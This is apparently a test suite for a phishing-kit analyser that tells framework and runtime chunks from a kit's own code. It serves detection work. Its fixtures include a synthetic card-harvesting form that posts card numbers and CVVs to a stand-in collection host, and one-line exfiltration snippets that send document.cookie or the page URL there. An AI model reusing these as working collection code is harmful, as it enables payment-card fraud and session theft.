import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { gunzipSync } from "node:zlib";

import { thirdPartyBuildFile, thirdPartyBundle } from "./third_party_code";

/** Real build output, as sites served it (fixtures/build_output/README.md). */
const fixture = (name: string) => gunzipSync(readFileSync(new URL(`./fixtures/build_output/${name}.gz`, import.meta.url))).toString("utf8");
const framework = fixture("next-framework-react18.js");
const webpackRuntime = fixture("next-webpack-runtime.js");
const turbopackRuntime = fixture("next16-turbopack-runtime.js");

const CHUNK_HEAD = "\"use strict\";(self.webpackChunk_N_E=self.webpackChunk_N_E||[]).push([[9774],{";
const CHUNK_TAIL = "}]);";
/** The framework chunk's module map: `4448:function(e,t,n){…},…`. */
const frameworkModules = framework.slice(CHUNK_HEAD.length, -CHUNK_TAIL.length);
const webpackChunk = (...modules: string[]) => `${CHUNK_HEAD}${modules.join(",")}${CHUNK_TAIL}`;

/** A kit's own module: what it collects and where it sends it, with enough of its own code to identify it. */
const kitModule = (id: number) => `${id}:function(e,t,n){"use strict";var r=n(7294);function s(e){return fetch("https://collect-kit-test.example/api/store",{method:"POST",body:JSON.stringify(e)})}t.default=function(){var e=r.useState({card:"",cvv:"",expiry:""}),t=e[0],n=e[1];return r.createElement("form",{onSubmit:function(e){e.preventDefault(),s(t).then(function(){window.location.href="https://www.dialogpay.com/"})}},${JSON.stringify("Bitte bestätigen Sie Ihre Kartendaten, um die Zahlung abzuschließen. ".repeat(14))})}}`;

describe("third-party bundles by content", () => {
	test("Next.js's framework chunk is React, ReactDOM and the scheduler, under any name (production campaign 381039176285426289)", () => {
		expect(createHash("sha256").update(framework).digest("hex")).toBe("33dc89018fe5aed90ddd9f9615cba7412569abfad7d4995d81001e532aac79c9");
		expect(Buffer.byteLength(framework)).toBe(129_980);
		expect(thirdPartyBundle(framework)).toBe("react, react-dom, scheduler");
		expect(thirdPartyBundle(Buffer.from(framework))).toBe("react, react-dom, scheduler");
	});

	test("the same React modules in a Turbopack chunk are the same third-party code", () => {
		const factories = frameworkModules.replace(/(^|,)(\d+):function\(/g, "$1$2,function(");
		const turbopack = (...extra: string[]) => `(globalThis.TURBOPACK||(globalThis.TURBOPACK=[])).push(["object"==typeof document?document.currentScript:void 0,${[factories, ...extra].join(",")}]);`;
		expect(thirdPartyBundle(turbopack())).toBe("react, react-dom, scheduler");
		// Several ids may share one factory, and arrow factories are as good as functions.
		expect(thirdPartyBundle(turbopack().replace("4448,function(e,t,n){", "4448,4449,(e,t,n)=>{"))).toBe("react, react-dom, scheduler");
		expect(thirdPartyBundle(turbopack("99", kitModule(99).slice("99:".length)))).toBeUndefined();
	});

	test("an app chunk with React inlined next to the kit's own module is the kit's code", () => {
		expect(thirdPartyBundle(webpackChunk(frameworkModules, kitModule(9001)))).toBeUndefined();
		expect(thirdPartyBundle(webpackChunk(kitModule(9001), frameworkModules))).toBeUndefined();
		// Two small own modules that add up to a kit file's size are no glue either.
		const half = (id: number) => `${id}:function(e,t,n){t.a=${JSON.stringify("x".repeat(600))}}`;
		expect(thirdPartyBundle(webpackChunk(frameworkModules, half(1), half(2)))).toBeUndefined();
	});

	test("glue below a kit file's size (a re-export, a chunk's push call) leaves a library chunk third-party, whatever strings, regexes and templates it holds", () => {
		const glue = "77:function(e,t,n){var a=\"}{\",b='])',c=/[}{\\/]+/g,d=`${{a:\"}\"}.a}{`;/* } */e.exports=[a,b,c,d,n(7294)]}";
		expect(thirdPartyBundle(webpackChunk(glue, frameworkModules))).toBe("react, react-dom, scheduler");
	});

	test("modules named by their node_modules path are their packages", () => {
		const named = (path: string, body: string) => `${JSON.stringify(path)}:function(e,t,n){${body}}`;
		const lodash = named("./node_modules/lodash/lodash.js", `t.x=${JSON.stringify("l".repeat(3_000))}`);
		const scoped = named("[project]/node_modules/@tanstack/query-core/build/index.js", `t.y=${JSON.stringify("q".repeat(3_000))}`);
		expect(thirdPartyBundle(webpackChunk(lodash, scoped))).toBe("@tanstack/query-core, lodash");
		expect(thirdPartyBundle(webpackChunk(lodash, named("./src/pages/login.js", `t.z=${JSON.stringify("k".repeat(3_000))}`)))).toBeUndefined();
	});

	test("a webpack or Turbopack runtime on its own is the bundler's code", () => {
		expect(thirdPartyBundle(webpackRuntime)).toBe("webpack runtime");
		expect(thirdPartyBundle(turbopackRuntime)).toBe("Turbopack runtime");
	});

	test("a runtime carrying the app's code is the kit's: one that sends data, or one too large to be a runtime alone", () => {
		expect(thirdPartyBundle(`${webpackRuntime};fetch("https://collect-kit-test.example/",{method:"POST",body:document.cookie});`)).toBeUndefined();
		expect(thirdPartyBundle(`${turbopackRuntime};navigator.sendBeacon("https://collect-kit-test.example/",location.href);`)).toBeUndefined();
		expect(thirdPartyBundle(`${webpackRuntime};var kit=${JSON.stringify("k".repeat(30_000))};`)).toBeUndefined();
	});

	test("a flat bundle cannot be told apart from the kit's own code: a Vite vendor chunk is left to its file name", () => {
		// Rollup hoists every module into one scope: there are no module boundaries to read.
		const vite = `var e={exports:{}},t={};/** @license React react.production.min.js */var r=Symbol.for("react.element");t.createElement=function(){return r};e.exports=t;var n=e.exports;export{n as R};${"var a=1;".repeat(400)}`;
		expect(thirdPartyBundle(vite)).toBeUndefined();
		expect(thirdPartyBuildFile("https://kit-test.example/assets/vendor-BxT3a9Qz.js")).toBe("Vite vendor chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/assets/react-vendor-C2kq_9-a.js")).toBe("Vite react-vendor chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/assets/index-BxT3a9Qz.js")).toBeUndefined();
	});

	test("hand-written kit code, an empty file, broken script text and non-script bytes are no third-party code", () => {
		expect(thirdPartyBundle(kitModule(1))).toBeUndefined();
		expect(thirdPartyBundle("")).toBeUndefined();
		expect(thirdPartyBundle(`${CHUNK_HEAD}4448:function(e,t,n){"unterminated`)).toBeUndefined();
		expect(thirdPartyBundle(Buffer.from([0xff, 0xfe, 0x00, 0x7b, 0x7d]))).toBeUndefined();
	});
});

describe("third-party build files by name", () => {
	test("framework, runtime, polyfill and default page chunks of Next.js, under any base path or asset host (production campaigns 381039186385310339, 381761610785494161)", () => {
		expect(thirdPartyBuildFile("https://indemnity-insurance.pages.dev/_next/static/chunks/framework-a070cbfff3c750c5.js")).toBe("Next.js framework chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/_next/static/chunks/turbopack-80da49f704d6686a.js")).toBe("Next.js turbopack chunk");
		expect(thirdPartyBuildFile("https://phishing.support/_next/static/chunks/turbopack-077hmtqrhcoji.js")).toBe("Next.js turbopack chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/v2/assets/_next/static/chunks/pages/_app-b110beaf8232503c.js")).toBe("Next.js pages/_app chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/v2/assets/_next/static/chunks/framework-945b357d4a851f4b.js")).toBe("Next.js framework chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/v2/assets/_next/static/chunks/main-6112f8dc20a72f47.js")).toBe("Next.js main chunk");
		expect(thirdPartyBuildFile("https://uk.tmconst.com/rc-3d72f8b8/_next/static/chunks/webpack-960c1bf3ed37977e.js")).toBe("Next.js webpack chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/_next/static/chunks/polyfills-42372ed130431b0a.js")).toBe("Next.js polyfills chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/_next/static/chunks/main-app-0a1b2c3d4e5f6a7b.js")).toBe("Next.js main-app chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/_next/static/chunks/app/_not-found/page-0a1b2c3d4e5f6a7b.js")).toBe("Next.js app/_not-found chunk");
	});

	test("the app's own chunks keep linking: pages, layouts, numbered chunks, the build manifest", () => {
		for (const path of ["pages/index-5964dacf692a3075.js", "4104-1b4a424c82c8de0c.js", "app/login/page-0a1b2c3d4e5f6a7b.js", "app/layout-0a1b2c3d4e5f6a7b.js", "0omdmsjhztqax.js"]) {
			expect(thirdPartyBuildFile(`https://kit-test.example/_next/static/chunks/${path}`)).toBeUndefined();
		}
		expect(thirdPartyBuildFile("https://kit-test.example/_next/static/6MuJ6dtYixIXO9OUJD0b_/_buildManifest.js")).toBeUndefined();
		// A kit's file merely called like a framework file, without a build hash, is its own.
		expect(thirdPartyBuildFile("https://kit-test.example/js/framework.js")).toBeUndefined();
		expect(thirdPartyBuildFile("https://kit-test.example/runtime.js")).toBeUndefined();
	});

	test("the framework and runtime chunks of Gatsby, Angular, Create React App, Vue CLI and webpack's vendor split", () => {
		expect(thirdPartyBuildFile("https://kit-test.example/framework-3f1e2d4c5b6a7980.js")).toBe("Gatsby framework chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/webpack-runtime-3f1e2d4c5b6a7980.js")).toBe("Gatsby webpack-runtime chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/polyfills-FFHMD2TL.js")).toBe("Angular polyfills chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/runtime.3f1e2d4c5b6a7980.js")).toBe("Angular runtime chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/static/js/runtime-main.3f1e2d4c.js")).toBe("Create React App runtime chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/js/chunk-vendors.3f1e2d4c.js")).toBe("Vue CLI vendor chunk");
		expect(thirdPartyBuildFile("https://kit-test.example/vendors~main.3f1e2d4c.chunk.js")).toBe("webpack vendor chunk");
		expect(thirdPartyBuildFile("not a url")).toBeUndefined();
	});
});
